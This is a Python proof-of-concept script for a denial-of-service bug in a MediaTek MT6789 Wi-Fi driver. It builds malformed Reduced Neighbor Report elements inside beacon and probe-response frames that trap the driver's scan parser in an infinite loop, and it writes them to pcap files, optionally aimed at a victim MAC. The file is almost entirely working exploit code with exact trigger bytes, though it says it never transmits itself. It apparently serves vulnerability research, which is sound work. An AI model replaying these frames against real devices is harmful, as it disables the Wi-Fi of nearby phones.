#!/usr/bin/env python3
"""
Offline PoC/trigger generator for the target RNR infinite-loop bug.

Target: wlan_drv_gen4m_6789.ko build 8c1d8558..., MT6789 / Redmi tanzanite.
Bug:    scanParsingRnrElement @ 0x14381c
        (reachable from Beacon / Probe Response during a cfg80211 scan).

SAFETY:
  * This script NEVER transmits. It only models the target loop and writes
    monitor-mode pcap files.
  * Any live RF validation must use a disposable test device/backup in an
    isolated RF environment (no external networks), never the primary phone.

Trigger IE: C9 04 B0 15 00 00
  C9            Reduced Neighbor Report element ID
  04            declared IE body length (deliberately too short)
  B0 15         u2TbttInfoHdr (little-endian) = 0x15B0
                  TBTT Info Count  = ((0x15B0 >> 4) & 0xF) + 1 = 12
                  TBTT Info Length =  (0x15B0 >> 8) & 0xFF    = 21
  00 00         ucOpClass = 0, ucChannelNum = 0

Target loop arithmetic at 0x143890:
  next = (u8)(current_offset + 4 + (count * tbtt_len))
       = (u8)(0 + 4 + 12 * 21)
       = (u8)(256)
       = 0
  Since 0 < IE_LEN(4), the loop re-reads offset 0 forever.
"""
import argparse
import json
import os
import sys

RNR_BODY = bytes.fromhex("b0150000")
RNR_IE = bytes([0xC9, len(RNR_BODY)]) + RNR_BODY
# Valid RNR control: TBTT len=7, count=0, opclass=0x83, channel=6,
# followed by one 7-byte TBTT info field. Target advances to offset 11.
RNR_VALID_BODY = bytes.fromhex("0007830600000000000000")
RNR_VALID_IE = bytes([0xC9, len(RNR_VALID_BODY)]) + RNR_VALID_BODY


def simulate_target_loop(ie: bytes, max_iters: int = 1_000_000):
    """Exact model of scanParsingRnrElement 0x143860..0x1438fc."""
    if len(ie) < 2 or ie[0] != 0xC9:
        raise ValueError("not an RNR IE")
    ie_len = ie[1]
    body = ie[2:]
    if ie_len == 0:
        return {"result": "exit", "reason": "zero_ie_len", "iters": 0}

    w28_allowed_len_mask = 0x1BE6
    offset = 0
    iters = 0
    first_step = None

    while True:
        iters += 1
        if iters > max_iters:
            return {
                "result": "nonterminating",
                "iters": iters,
                "stuck_offset": offset,
                "first_step": first_step,
            }

        # Bounds note: target reads 3 bytes from body[offset] without a
        # pre-check; our crafted IE has 4 body bytes and offset stays 0.
        if offset + 3 > len(body):
            return {"result": "exit", "reason": "read_past_body",
                    "iters": iters, "offset": offset}
        w20 = int.from_bytes(body[offset:offset + 2], "little")
        tbtt_len = (w20 >> 8) & 0xFF

        # 0x1438b8 / 0x143904: accepted lengths are >=13 (as long as the
        # u8 value is reachable through the second compare), or the explicit
        # mask {1,2,5,6,7,8,9,10,12}.
        accept = False
        if tbtt_len > 0x0C:
            accept = ((tbtt_len - 0x0D) & 0xFFFF) < 0xF3
        else:
            accept = ((1 << tbtt_len) & w28_allowed_len_mask) != 0
        if not accept:
            return {"result": "exit", "reason": "rejected_tbtt_len",
                    "iters": iters, "offset": offset, "tbtt_len": tbtt_len}

        count = ((w20 >> 4) & 0xF) + 1
        old_offset = offset
        offset = (offset + 4 + count * tbtt_len) & 0xFF
        if first_step is None:
            first_step = {
                "offset_in": old_offset,
                "w20": f"0x{w20:04x}",
                "count": count,
                "tbtt_len": tbtt_len,
                "raw_next": old_offset + 4 + count * tbtt_len,
                "masked_offset_out": offset,
                "ie_len": ie_len,
            }
        if offset >= ie_len:
            return {"result": "exit", "reason": "offset_ge_ie_len",
                    "iters": iters, "offset": offset,
                    "first_step": first_step}


def freq_for_channel(channel: int) -> int:
    if 1 <= channel <= 13:
        return 2407 + 5 * channel
    if channel == 14:
        return 2484
    if 32 <= channel <= 177:
        return 5000 + 5 * channel
    raise ValueError(f"unsupported 2.4/5 GHz channel {channel}")


def build_frames(bssid: str, ssid: str, channel: int, sta_mac: str = None,
                 benign: bool = False, valid_rnr: bool = False,
                 privacy: bool = False):
    from scapy.all import (
        Dot11, Dot11Beacon, Dot11Elt, Dot11ProbeResp, RadioTap,
    )

    freq = freq_for_channel(channel)
    radiotap = RadioTap(present="Channel", ChannelFrequency=freq,
                        ChannelFlags=0x00A0)  # CCK + 2GHz

    rates = bytes.fromhex("82848b960c121824")
    cap = "ESS+privacy" if privacy else "ESS"
    # DS Parameter Set carries the channel number for legacy scan parsing.
    ies = (
        Dot11Elt(ID=0, info=ssid.encode("ascii")[:32]) /
        Dot11Elt(ID=1, info=rates) /
        Dot11Elt(ID=3, info=bytes([channel]))
    )
    if valid_rnr:
        ies = ies / Dot11Elt(ID=0xC9, info=RNR_VALID_BODY)
    elif not benign:
        ies = ies / Dot11Elt(ID=0xC9, info=RNR_BODY)

    beacon = (
        radiotap /
        Dot11(type=0, subtype=8,
              addr1="ff:ff:ff:ff:ff:ff",
              addr2=bssid, addr3=bssid) /
        Dot11Beacon(cap=cap) /
        ies
    )

    # Probe Response uses DA=STA when supplied; otherwise broadcast. The
    # target accepts broadcast probe responses (fgIsBC, not fgIsMC).
    da = sta_mac or "ff:ff:ff:ff:ff:ff"
    probe_resp = (
        radiotap /
        Dot11(type=0, subtype=5,
              addr1=da, addr2=bssid, addr3=bssid) /
        Dot11ProbeResp(cap=cap) /
        ies
    )
    return beacon, probe_resp


def main():
    ap = argparse.ArgumentParser(
        description="Generate offline pcap triggers for the RNR infinite-loop bug")
    ap.add_argument("--out", default="/tmp/rnr_dos_trigger.pcap",
                    help="output pcap path (no frames are transmitted)")
    ap.add_argument("--channel", type=int, default=6,
                    help="2.4/5 GHz channel to encode in RadioTap (default: 6)")
    ap.add_argument("--bssid", default="02:11:22:33:44:55",
                    help="malicious beacon/probe-response BSSID")
    ap.add_argument("--ssid", default="lab-rnr-trigger",
                    help="SSID used in the trigger frames")
    ap.add_argument("--sta-mac", default=None,
                    help="optional victim STA MAC for unicast Probe Response DA")
    ap.add_argument("--repeat", type=int, default=16,
                    help="number of copies of each frame in the pcap")
    ap.add_argument("--mode", choices=["beacon", "probe", "both"],
                    default="both", help="which frame types to write")
    ap.add_argument("--benign", action="store_true",
                    help="control mode: omit the RNR IE")
    ap.add_argument("--valid-rnr", action="store_true",
                    help="control mode: include a valid non-looping RNR IE")
    ap.add_argument("--privacy", action="store_true",
                    help="set the 802.11 Privacy capability bit")
    ap.add_argument("--json", action="store_true",
                    help="print a JSON summary")
    args = ap.parse_args()

    loop = simulate_target_loop(RNR_IE)
    if loop["result"] != "nonterminating":
        print("ERROR: crafted IE did not model as nonterminating:", loop,
              file=sys.stderr)
        return 2
    if args.benign:
        loop = {"result": "skipped_benign_control",
                "note": "RNR IE omitted"}
    elif args.valid_rnr:
        vloop = simulate_target_loop(RNR_VALID_IE)
        loop = {"result": "valid_rnr_control",
                "valid_ie_hex": RNR_VALID_IE.hex(),
                "model": vloop}

    try:
        from scapy.all import wrpcap
    except ImportError as e:
        print("ERROR: scapy is required:", e, file=sys.stderr)
        return 2

    beacon, probe_resp = build_frames(
        args.bssid, args.ssid, args.channel, args.sta_mac,
        benign=args.benign, valid_rnr=args.valid_rnr,
        privacy=args.privacy)

    frames = []
    if args.mode in ("beacon", "both"):
        frames.extend([beacon] * max(1, args.repeat))
    if args.mode in ("probe", "both"):
        frames.extend([probe_resp] * max(1, args.repeat))

    os.makedirs(os.path.dirname(os.path.abspath(args.out)), exist_ok=True)
    wrpcap(args.out, frames)

    summary = {
        "target": "scanParsingRnrElement @ 0x14381c",
        "rnr_ie_hex": RNR_IE.hex(),
        "loop_model": loop,
        "pcap": os.path.abspath(args.out),
        "frame_count": len(frames),
        "channel": args.channel,
        "frequency_mhz": freq_for_channel(args.channel),
        "bssid": args.bssid,
        "ssid": args.ssid,
        "mode": args.mode,
        "benign_control": bool(args.benign),
        "valid_rnr_control": bool(args.valid_rnr),
        "privacy": bool(args.privacy),
        "transmitted": False,
    }
    if args.json:
        print(json.dumps(summary, indent=2))
    else:
        print("RNR IE:", RNR_IE.hex())
        print("Loop model:", loop["result"],
              "at offset", loop.get("stuck_offset"),
              "first step:", loop.get("first_step"))
        print(f"Wrote {len(frames)} frames to {summary['pcap']} "
              f"(channel {args.channel} / {summary['frequency_mhz']} MHz)")
        print("No frames were transmitted.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
